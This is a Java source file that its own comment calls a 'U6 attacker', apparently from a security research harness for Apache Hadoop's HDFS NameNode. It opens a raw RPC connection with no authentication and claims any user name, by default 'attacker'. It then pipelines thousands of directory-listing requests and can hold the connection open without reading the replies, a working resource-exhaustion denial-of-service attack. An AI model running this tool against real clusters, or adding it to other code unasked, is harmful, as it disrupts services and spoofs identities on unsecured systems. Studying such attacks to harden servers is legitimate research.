import java.io.*;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.security.SecureRandom;
import java.util.*;
import java.util.concurrent.atomic.AtomicLong;
import org.apache.hadoop.thirdparty.protobuf.ByteString;
import org.apache.hadoop.thirdparty.protobuf.Message;
import org.apache.hadoop.ipc.protobuf.RpcHeaderProtos.*;
import org.apache.hadoop.ipc.protobuf.IpcConnectionContextProtos.*;
import org.apache.hadoop.ipc.protobuf.ProtobufRpcEngine2Protos.RequestHeaderProto;
import org.apache.hadoop.hdfs.protocol.proto.ClientNamenodeProtocolProtos.*;

/**
 * U6 attacker (design §2.5). Plain java.net.Socket, no Hadoop Client: one TCP connection to the NameNode
 * client RPC port, connection header (hrpc, 9, 0, 0 = auth NONE) and a connection-context frame claiming
 * user --user, then N pipelined getListing call frames built with Hadoop's own generated protobuf classes
 * as Client/ProtobufRpcEngine2 build them.
 *   --mode noread : never reads the socket; after the last frame holds until --close-file exists (or --hold
 *                   seconds pass), then closes. --drain-at-end reads to EOF after the hold (T-purge only).
 *   --mode read   : a reader thread reads every response (4-byte length + body), counts them, records the
 *                   first 3 lengths and decodes the first (header status, entries, remainingEntries).
 *   --pause-at K --resume-file F : after K frames flush, log "pause" and wait until F exists (D-hist).
 * Output: one JSON line per event on stdout (epoch ms in "t").
 */
public class PipeList {
  static PrintStream out = System.out;
  static synchronized void log(String ev, String kv) {
    out.println("{\"t\":" + System.currentTimeMillis() + ",\"ev\":\"" + ev + "\"" + (kv.isEmpty() ? "" : "," + kv) + "}");
    out.flush();
  }

  static byte[] frame(Message... msgs) throws IOException {
    ByteArrayOutputStream b = new ByteArrayOutputStream();
    for (Message m : msgs) m.writeDelimitedTo(b);
    byte[] body = b.toByteArray();
    ByteArrayOutputStream f = new ByteArrayOutputStream();
    new DataOutputStream(f).writeInt(body.length);
    f.write(body);
    return f.toByteArray();
  }

  public static void main(String[] a) throws Exception {
    Map<String, String> o = new HashMap<>();
    for (int i = 0; i < a.length; i++) {
      if (a[i].equals("--drain-at-end")) { o.put("drain", "1"); continue; }
      o.put(a[i].substring(2), a[++i]);
    }
    String host = o.get("host"); int port = Integer.parseInt(o.getOrDefault("port", "8020"));
    String path = o.getOrDefault("path", "/oc28/d"); final int n = Integer.parseInt(o.get("n"));
    String mode = o.getOrDefault("mode", "noread"); long hold = Long.parseLong(o.getOrDefault("hold", "300"));
    String closeFile = o.getOrDefault("close-file", ""); String user = o.getOrDefault("user", "attacker");
    final int pauseAt = Integer.parseInt(o.getOrDefault("pause-at", "0")); final String resumeFile = o.getOrDefault("resume-file", "");
    boolean drain = o.containsKey("drain");
    final String proto = "org.apache.hadoop.hdfs.protocol.ClientProtocol";

    byte[] cid = new byte[16]; new SecureRandom().nextBytes(cid);
    final ByteString clientId = ByteString.copyFrom(cid);
    byte[] ctx = frame(RpcRequestHeaderProto.newBuilder().setRpcKind(RpcKindProto.RPC_PROTOCOL_BUFFER)
            .setRpcOp(RpcRequestHeaderProto.OperationProto.RPC_FINAL_PACKET).setCallId(-3).setClientId(clientId)
            .setRetryCount(-1).build(),
        IpcConnectionContextProto.newBuilder().setProtocol(proto)
            .setUserInfo(UserInformationProto.newBuilder().setEffectiveUser(user)).build());
    final RequestHeaderProto rh = RequestHeaderProto.newBuilder().setMethodName("getListing")
        .setDeclaringClassProtocolName(proto).setClientProtocolVersion(1).build();
    final GetListingRequestProto req = GetListingRequestProto.newBuilder().setSrc(path)
        .setStartAfter(ByteString.EMPTY).setNeedLocation(false).build();
    final byte[] f0 = callFrame(clientId, rh, req, 0);

    final Socket s = new Socket();
    s.connect(new InetSocketAddress(host, port), 10000);
    log("start", "\"host\":\"" + host + "\",\"port\":" + port + ",\"path\":\"" + path + "\",\"n\":" + n + ",\"mode\":\"" + mode
        + "\",\"user\":\"" + user + "\",\"ctx_frame_bytes\":" + ctx.length + ",\"call_frame_bytes\":" + f0.length
        + ",\"lport\":" + s.getLocalPort() + ",\"rcvbuf\":" + s.getReceiveBufferSize() + ",\"sndbuf\":" + s.getSendBufferSize());
    final OutputStream os = new BufferedOutputStream(s.getOutputStream(), 65536);
    os.write(new byte[] {'h', 'r', 'p', 'c', 9, 0, 0});
    os.write(ctx);

    final AtomicLong sent = new AtomicLong();
    final long[] recvd = new long[1]; final long[] recvBytes = new long[1];
    Thread reader = null;
    if (mode.equals("read")) {
      reader = new Thread(() -> {
        try {
          DataInputStream in = new DataInputStream(new BufferedInputStream(s.getInputStream(), 1 << 20));
          List<Integer> first = new ArrayList<>();
          while (recvd[0] < n) {
            int len = in.readInt(); byte[] body = new byte[len]; in.readFully(body);
            recvd[0]++; recvBytes[0] += len + 4;
            if (first.size() < 3) first.add(len + 4);
            if (recvd[0] == 1) {
              ByteArrayInputStream bi = new ByteArrayInputStream(body);
              RpcResponseHeaderProto h = RpcResponseHeaderProto.parseDelimitedFrom(bi);
              String extra = "";
              if (h.getStatus() == RpcResponseHeaderProto.RpcStatusProto.SUCCESS) {
                GetListingResponseProto r = GetListingResponseProto.parseDelimitedFrom(bi);
                extra = ",\"entries\":" + r.getDirList().getPartialListingCount() + ",\"remaining\":" + r.getDirList().getRemainingEntries()
                    + (r.getDirList().getPartialListingCount() > 0 ? ",\"name_len\":" + r.getDirList().getPartialListing(0).getPath().size()
                       + ",\"owner\":\"" + r.getDirList().getPartialListing(0).getOwner() + "\"" : "");
              } else {
                extra = ",\"error\":\"" + h.getExceptionClassName() + "\"";
              }
              log("first_response", "\"callId\":" + h.getCallId() + ",\"status\":\"" + h.getStatus() + "\",\"frame_bytes\":" + (len + 4) + extra);
            }
            if (recvd[0] % 500 == 0) log("recv", "\"count\":" + recvd[0] + ",\"bytes\":" + recvBytes[0]);
          }
          log("recv_done", "\"count\":" + recvd[0] + ",\"bytes\":" + recvBytes[0] + ",\"first_lengths\":\"" + first + "\"");
        } catch (Throwable e) {
          log("recv_error", "\"count\":" + recvd[0] + ",\"err\":\"" + e.getClass().getName() + ": " + String.valueOf(e.getMessage()).replace('"', '\'') + "\"");
        }
      });
      reader.setDaemon(true); reader.start();
    }

    Thread writer = new Thread(() -> {
      try {
        for (int i = 0; i < n; i++) {
          os.write(i == 0 ? f0 : callFrame(clientId, rh, req, i));
          sent.set(i + 1);
          if ((i + 1) % 500 == 0 || i + 1 == n) log("sent", "\"i\":" + (i + 1));
          if (pauseAt > 0 && i + 1 == pauseAt) {
            os.flush(); log("pause", "\"i\":" + (i + 1));
            while (!new File(resumeFile).exists()) Thread.sleep(200);
            log("resume", "\"i\":" + (i + 1));
          }
        }
        os.flush();
        log("sent_done", "\"sent\":" + sent.get());
      } catch (Throwable e) {
        log("send_error", "\"sent\":" + sent.get() + ",\"err\":\"" + e.getClass().getName() + ": " + String.valueOf(e.getMessage()).replace('"', '\'') + "\"");
      }
    });
    writer.setDaemon(true); writer.start();

    // hold: until the close file exists, or `hold` seconds after the writer ends (safety)
    long tEnd = Long.MAX_VALUE;
    while (true) {
      if (!closeFile.isEmpty() && new File(closeFile).exists()) { log("close_file_seen", "\"sent\":" + sent.get()); break; }
      if (!writer.isAlive() && tEnd == Long.MAX_VALUE) tEnd = System.currentTimeMillis() + hold * 1000;
      if (System.currentTimeMillis() > tEnd) { log("hold_end", "\"sent\":" + sent.get()); break; }
      Thread.sleep(200);
    }
    if (drain && !mode.equals("read")) {
      long b = 0; String how;
      try {
        s.setSoTimeout(20000); InputStream in = s.getInputStream(); byte[] buf = new byte[1 << 20]; int r;
        while ((r = in.read(buf)) >= 0) b += r;
        how = "eof";
      } catch (IOException e) { how = e.getClass().getName() + ": " + String.valueOf(e.getMessage()).replace('"', '\''); }
      log("drain", "\"bytes\":" + b + ",\"how\":\"" + how + "\"");
    }
    log("end", "\"sent\":" + sent.get() + ",\"received\":" + recvd[0] + ",\"recv_bytes\":" + recvBytes[0]);
    s.close();
    System.exit(0);
  }

  static byte[] callFrame(ByteString clientId, RequestHeaderProto rh, GetListingRequestProto req, int callId) throws IOException {
    return frame(RpcRequestHeaderProto.newBuilder().setRpcKind(RpcKindProto.RPC_PROTOCOL_BUFFER)
        .setRpcOp(RpcRequestHeaderProto.OperationProto.RPC_FINAL_PACKET).setCallId(callId).setClientId(clientId)
        .setRetryCount(-1).build(), rh, req);
  }
}
